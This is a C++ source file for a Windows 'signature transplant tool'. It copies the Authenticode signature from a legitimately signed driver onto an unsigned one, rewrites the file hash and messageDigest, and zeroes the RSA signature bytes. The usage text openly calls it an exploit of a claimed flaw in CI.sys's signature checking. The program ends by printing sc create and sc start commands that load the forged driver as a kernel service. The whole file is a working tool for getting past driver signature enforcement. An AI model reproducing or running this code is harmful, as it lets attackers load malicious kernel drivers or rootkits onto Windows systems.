// signature transplant tool
// takes a signature from a legitimately signed driver and transplants it
// to an unsigned driver, updating the hash and zeroing the RSA signature

#include <windows.h>
#include <wincrypt.h>
#include <wintrust.h>
#include <mscat.h>
#include <bcrypt.h>
#include <imagehlp.h>
#include <stdio.h>
#include <vector>
#include <string>

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "imagehlp.lib")
#pragma comment(lib, "wintrust.lib")
#pragma comment(lib, "advapi32.lib")

// calculate authenticode hash of a PE file
// useSHA1: true for SHA1 (20 bytes), false for SHA256 (32 bytes)
bool calculateAuthenticodeHash(const wchar_t* filePath, std::vector<BYTE>& hash, bool useSHA1 = false) {
    HANDLE hFile = CreateFileW(filePath, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    // use CryptCAT APIs for authenticode hash
    HCATADMIN hCatAdmin = nullptr;

    if (useSHA1) {
        // use legacy API for SHA1
        if (!CryptCATAdminAcquireContext(&hCatAdmin, nullptr, 0)) {
            CloseHandle(hFile);
            return false;
        }

        DWORD hashSize = 0;
        CryptCATAdminCalcHashFromFileHandle(hFile, &hashSize, nullptr, 0);

        if (hashSize == 0) {
            CryptCATAdminReleaseContext(hCatAdmin, 0);
            CloseHandle(hFile);
            return false;
        }

        hash.resize(hashSize);
        if (!CryptCATAdminCalcHashFromFileHandle(hFile, &hashSize, hash.data(), 0)) {
            CryptCATAdminReleaseContext(hCatAdmin, 0);
            CloseHandle(hFile);
            return false;
        }
    } else {
        // use newer API for SHA256
        if (!CryptCATAdminAcquireContext2(&hCatAdmin, nullptr, BCRYPT_SHA256_ALGORITHM, nullptr, 0)) {
            CryptCATAdminReleaseContext(hCatAdmin, 0);
            CloseHandle(hFile);
            return false;
        }

        DWORD hashSize = 0;
        CryptCATAdminCalcHashFromFileHandle2(hCatAdmin, hFile, &hashSize, nullptr, 0);

        if (hashSize == 0) {
            CryptCATAdminReleaseContext(hCatAdmin, 0);
            CloseHandle(hFile);
            return false;
        }

        hash.resize(hashSize);
        if (!CryptCATAdminCalcHashFromFileHandle2(hCatAdmin, hFile, &hashSize, hash.data(), 0)) {
            CryptCATAdminReleaseContext(hCatAdmin, 0);
            CloseHandle(hFile);
            return false;
        }
    }

    CryptCATAdminReleaseContext(hCatAdmin, 0);
    CloseHandle(hFile);
    return true;
}

// extract signature from a signed PE
bool extractSignature(const wchar_t* signedFile, std::vector<BYTE>& signature, DWORD& certOffset) {
    HANDLE hFile = CreateFileW(signedFile, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD fileSize = GetFileSize(hFile, nullptr);
    std::vector<BYTE> fileData(fileSize);
    DWORD bytesRead;
    ReadFile(hFile, fileData.data(), fileSize, &bytesRead, nullptr);
    CloseHandle(hFile);

    // parse PE
    auto dosHeader = (IMAGE_DOS_HEADER*)fileData.data();
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return false;

    auto ntHeaders = (IMAGE_NT_HEADERS64*)(fileData.data() + dosHeader->e_lfanew);
    bool is64 = ntHeaders->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;

    IMAGE_DATA_DIRECTORY* securityDir;
    if (is64) {
        securityDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY];
    } else {
        auto ntHeaders32 = (IMAGE_NT_HEADERS32*)(fileData.data() + dosHeader->e_lfanew);
        securityDir = &ntHeaders32->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY];
    }

    if (securityDir->VirtualAddress == 0 || securityDir->Size == 0) {
        printf("[-] no signature in source file\n");
        return false;
    }

    certOffset = securityDir->VirtualAddress;
    signature.assign(
        fileData.begin() + securityDir->VirtualAddress,
        fileData.begin() + securityDir->VirtualAddress + securityDir->Size
    );

    printf("[+] extracted signature: %zu bytes from offset 0x%X\n", signature.size(), certOffset);
    return true;
}

// find and replace hash in PKCS#7 blob
bool replaceHashInSignature(std::vector<BYTE>& signature, const std::vector<BYTE>& oldHash, const std::vector<BYTE>& newHash) {
    if (oldHash.size() != newHash.size()) {
        printf("[-] hash sizes don't match: %zu vs %zu\n", oldHash.size(), newHash.size());
        return false;
    }

    // scan for the old hash in the signature
    BYTE* sigData = signature.data() + 8; // skip WIN_CERTIFICATE header
    DWORD sigSize = (DWORD)signature.size() - 8;

    int found = 0;

    // method 1: direct search
    for (DWORD i = 0; i < sigSize - oldHash.size(); i++) {
        if (memcmp(&sigData[i], oldHash.data(), oldHash.size()) == 0) {
            printf("[+] found hash (direct) at offset 0x%X\n", i + 8);
            memcpy(&sigData[i], newHash.data(), newHash.size());
            found++;
        }
    }

    // method 2: search for hash with ASN.1 OCTET STRING prefix (04 14 for SHA1, 04 20 for SHA256)
    if (found == 0) {
        BYTE expectedLen = (BYTE)oldHash.size();
        for (DWORD i = 0; i < sigSize - oldHash.size() - 2; i++) {
            if (sigData[i] == 0x04 && sigData[i+1] == expectedLen) {
                if (memcmp(&sigData[i+2], oldHash.data(), oldHash.size()) == 0) {
                    printf("[+] found hash (with OCTET STRING) at offset 0x%X\n", i + 8 + 2);
                    memcpy(&sigData[i+2], newHash.data(), newHash.size());
                    found++;
                }
            }
        }
    }

    // method 3: dump some hash-sized sequences to help debug
    if (found == 0) {
        printf("[!] Hash not found. Looking for potential hash locations...\n");
        printf("[!] Expected hash: ");
        for (size_t i = 0; i < oldHash.size(); i++) printf("%02X", oldHash[i]);
        printf("\n");

        // look for OCTET STRING with SHA1 length
        for (DWORD i = 0; i < sigSize - 22; i++) {
            if (sigData[i] == 0x04 && sigData[i+1] == 0x14) { // OCTET STRING, 20 bytes
                printf("    OCTET STRING at 0x%X: ", i + 8);
                for (int j = 0; j < 20; j++) printf("%02X", sigData[i+2+j]);
                printf("\n");
            }
        }
    }

    printf("[+] replaced %d hash occurrences\n", found);
    return found > 0;
}

// zero out RSA signature bytes in PKCS#7
int zeroRSASignatures(std::vector<BYTE>& signature) {
    BYTE* data = signature.data() + 8; // skip WIN_CERTIFICATE header
    DWORD size = (DWORD)signature.size() - 8;

    int zeroed = 0;

    for (DWORD i = 0; i < size - 6; i++) {
        if (data[i] == 0x04) { // OCTET STRING
            DWORD sigLen = 0;
            DWORD headerLen = 0;

            if (data[i+1] == 0x81) {
                // Long form, 1-byte length (for 128-255 bytes)
                sigLen = data[i+2];
                headerLen = 3;
            } else if (data[i+1] == 0x82) {
                // Long form, 2-byte length (for 256+ bytes)
                sigLen = (data[i+2] << 8) | data[i+3];
                headerLen = 4;
            } else if ((data[i+1] & 0x80) == 0) {
                // Short form (for < 128 bytes) - skip these, not RSA signatures
                continue;
            } else {
                continue;
            }

            // RSA signatures are typically 128, 256, 384, or 512 bytes
            if (sigLen >= 128 && sigLen <= 512 && i + headerLen + sigLen <= size) {
                // Additional check: RSA signatures have high entropy, check first bytes aren't all zero
                bool looksLikeSig = false;
                for (DWORD j = 0; j < min(16UL, sigLen); j++) {
                    if (data[i + headerLen + j] != 0) {
                        looksLikeSig = true;
                        break;
                    }
                }

                if (looksLikeSig) {
                    printf("[+] zeroing signature at offset 0x%X (%d bytes, header %d)\n",
                        i + 8, sigLen, headerLen);
                    memset(&data[i + headerLen], 0, sigLen);
                    zeroed++;
                }
            }
        }
    }

    return zeroed;
}

// attach signature to unsigned PE
bool attachSignature(const wchar_t* unsignedFile, const wchar_t* outputFile, const std::vector<BYTE>& signature) {
    // read unsigned file
    HANDLE hFile = CreateFileW(unsignedFile, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD fileSize = GetFileSize(hFile, nullptr);
    std::vector<BYTE> fileData(fileSize);
    DWORD bytesRead;
    ReadFile(hFile, fileData.data(), fileSize, &bytesRead, nullptr);
    CloseHandle(hFile);

    // parse PE
    auto dosHeader = (IMAGE_DOS_HEADER*)fileData.data();
    auto ntHeaders = (IMAGE_NT_HEADERS64*)(fileData.data() + dosHeader->e_lfanew);
    bool is64 = ntHeaders->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;

    // calculate where to put signature (align to 8 bytes)
    DWORD sigOffset = (fileSize + 7) & ~7;
    DWORD newFileSize = sigOffset + (DWORD)signature.size();

    // resize file data
    fileData.resize(newFileSize, 0);

    // update PE headers with new signature location
    if (is64) {
        ntHeaders = (IMAGE_NT_HEADERS64*)(fileData.data() + dosHeader->e_lfanew);
        ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY].VirtualAddress = sigOffset;
        ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY].Size = (DWORD)signature.size();
    } else {
        auto ntHeaders32 = (IMAGE_NT_HEADERS32*)(fileData.data() + dosHeader->e_lfanew);
        ntHeaders32->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY].VirtualAddress = sigOffset;
        ntHeaders32->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY].Size = (DWORD)signature.size();
    }

    // copy signature
    memcpy(fileData.data() + sigOffset, signature.data(), signature.size());

    // write output file
    hFile = CreateFileW(outputFile, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD written;
    WriteFile(hFile, fileData.data(), newFileSize, &written, nullptr);
    CloseHandle(hFile);

    printf("[+] wrote output file: %d bytes\n", written);
    return true;
}

void printUsage() {
    printf("Signature Transplant Tool\n\n");
    printf("Transplants a signature from a signed driver to an unsigned driver,\n");
    printf("updating the hash and zeroing the RSA signature.\n\n");
    printf("Usage:\n");
    printf("  sig_transplant.exe <signed.sys> <unsigned.sys> <output.sys>\n\n");
    printf("This exploits the zero-sig bypass where CI.sys doesn't verify\n");
    printf("the actual RSA signature bytes.\n");
}

int wmain(int argc, wchar_t* argv[]) {
    if (argc < 4) {
        printUsage();
        return 1;
    }

    const wchar_t* signedFile = argv[1];
    const wchar_t* unsignedFile = argv[2];
    const wchar_t* outputFile = argv[3];

    printf("[*] Signature Transplant Tool\n\n");

    // step 1: calculate SHA1 hash of the signed file (signature uses SHA1)
    printf("[*] Calculating SHA1 hash of signed file...\n");
    std::vector<BYTE> signedHash;
    if (!calculateAuthenticodeHash(signedFile, signedHash, true)) {
        printf("[-] Failed to calculate SHA1 hash of signed file\n");
        return 1;
    }
    printf("[+] Signed file SHA1 hash (%zu bytes): ", signedHash.size());
    for (size_t i = 0; i < signedHash.size(); i++) printf("%02X", signedHash[i]);
    printf("\n\n");

    // step 2: calculate SHA1 hash of the unsigned file (must match algorithm)
    printf("[*] Calculating SHA1 hash of unsigned file...\n");
    std::vector<BYTE> unsignedHash;
    if (!calculateAuthenticodeHash(unsignedFile, unsignedHash, true)) {
        printf("[-] Failed to calculate SHA1 hash of unsigned file\n");
        return 1;
    }
    printf("[+] Unsigned file SHA1 hash (%zu bytes): ", unsignedHash.size());
    for (size_t i = 0; i < unsignedHash.size(); i++) printf("%02X", unsignedHash[i]);
    printf("\n\n");

    // step 3: extract signature from signed file
    printf("[*] Extracting signature from signed file...\n");
    std::vector<BYTE> signature;
    DWORD certOffset;
    if (!extractSignature(signedFile, signature, certOffset)) {
        printf("[-] Failed to extract signature\n");
        return 1;
    }
    printf("\n");

    // step 4: replace hash in signature
    printf("[*] Replacing file hash in signature...\n");
    if (!replaceHashInSignature(signature, signedHash, unsignedHash)) {
        printf("[-] Failed to find/replace hash in signature\n");
        printf("[!] Hashes might use different algorithms\n");
        return 1;
    }
    printf("\n");

    // step 4b: find and update messageDigest
    // messageDigest = SHA1 of the content (SpcIndirectDataContent)
    // First, find the SpcIndirectDataContent in the PKCS#7 and calculate its hash
    // Then find and replace the messageDigest
    printf("[*] Updating messageDigest...\n");

    BYTE* sigData = signature.data() + 8;
    DWORD sigSize = (DWORD)signature.size() - 8;

    // SPC_INDIRECT_DATA_OBJID: 1.3.6.1.4.1.311.2.1.4 = 2B 06 01 04 01 82 37 02 01 04
    BYTE spcIndirectOid[] = {0x2B, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x02, 0x01, 0x04};

    // Find SpcIndirectDataContent
    DWORD spcStart = 0, spcLen = 0;
    for (DWORD i = 0; i < sigSize - sizeof(spcIndirectOid) - 10; i++) {
        if (memcmp(&sigData[i], spcIndirectOid, sizeof(spcIndirectOid)) == 0) {
            printf("[+] Found SpcIndirectData OID at 0x%X\n", i + 8);

            // The content follows after the OID and a context tag [0]
            // Look for the SEQUENCE that contains the actual content
            for (DWORD j = i + sizeof(spcIndirectOid); j < min(i + 20, sigSize - 4); j++) {
                if (sigData[j] == 0xA0) { // context tag [0]
                    DWORD contentLen = 0;
                    DWORD lenBytes = 1;
                    if (sigData[j+1] & 0x80) {
                        int numLenBytes = sigData[j+1] & 0x7F;
                        lenBytes = 1 + numLenBytes;
                        for (int k = 0; k < numLenBytes; k++) {
                            contentLen = (contentLen << 8) | sigData[j+2+k];
                        }
                    } else {
                        contentLen = sigData[j+1];
                    }

                    spcStart = j + 1 + lenBytes; // start of content (after length)
                    spcLen = contentLen;
                    printf("[+] SpcIndirectDataContent at 0x%X, len %d\n", spcStart + 8, spcLen);
                    break;
                }
            }
            break;
        }
    }

    if (spcLen > 0 && spcStart + spcLen <= sigSize) {
        // Calculate SHA1 of the SpcIndirectDataContent
        HCRYPTPROV hProv = 0;
        HCRYPTHASH hHash = 0;
        BYTE newMsgDigest[20];
        DWORD hashLen = 20;

        if (CryptAcquireContext(&hProv, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
            if (CryptCreateHash(hProv, CALG_SHA1, 0, 0, &hHash)) {
                if (CryptHashData(hHash, &sigData[spcStart], spcLen, 0)) {
                    CryptGetHashParam(hHash, HP_HASHVAL, newMsgDigest, &hashLen, 0);
                    printf("[+] New messageDigest: ");
                    for (int i = 0; i < 20; i++) printf("%02X", newMsgDigest[i]);
                    printf("\n");
                }
                CryptDestroyHash(hHash);
            }
            CryptReleaseContext(hProv, 0);
        }

        // Now find and replace messageDigest in authenticatedAttributes
        // messageDigest OID: 1.2.840.113549.1.9.4 = 2A 86 48 86 F7 0D 01 09 04
        BYTE msgDigestOid[] = {0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x09, 0x04};

        bool foundMsgDigest = false;
        for (DWORD i = 0; i < sigSize - 40; i++) {
            if (memcmp(&sigData[i], msgDigestOid, sizeof(msgDigestOid)) == 0) {
                printf("[+] Found messageDigest OID at 0x%X\n", i + 8);

                // Look for OCTET STRING with 20-byte hash
                for (DWORD j = i + sizeof(msgDigestOid); j < min(i + 30, sigSize - 22); j++) {
                    if (sigData[j] == 0x04 && sigData[j+1] == 0x14) {
                        printf("[+] Old messageDigest at 0x%X: ", j + 8 + 2);
                        for (int k = 0; k < 20; k++) printf("%02X", sigData[j+2+k]);
                        printf("\n");

                        // Replace with new hash
                        memcpy(&sigData[j+2], newMsgDigest, 20);
                        printf("[+] Replaced messageDigest with new value\n");
                        foundMsgDigest = true;
                        break;
                    }
                }
                break;
            }
        }

        if (!foundMsgDigest) {
            printf("[!] Could not locate messageDigest to replace\n");
        }
    } else {
        printf("[!] Could not find SpcIndirectDataContent\n");
    }
    printf("\n");

    // step 5: zero RSA signatures
    printf("[*] Zeroing RSA signatures...\n");
    int zeroed = zeroRSASignatures(signature);
    if (zeroed == 0) {
        printf("[!] Warning: no RSA signatures found to zero\n");
    }
    printf("\n");

    // step 6: attach signature to unsigned file
    printf("[*] Attaching modified signature to unsigned file...\n");
    if (!attachSignature(unsignedFile, outputFile, signature)) {
        printf("[-] Failed to attach signature\n");
        return 1;
    }

    printf("\n[+] SUCCESS! Transplanted signature created.\n");
    printf("[+] Output: %ls\n", outputFile);
    printf("\n[*] Test with:\n");
    printf("    sc create test type=kernel binPath=\"%ls\"\n", outputFile);
    printf("    sc start test\n");

    return 0;
}
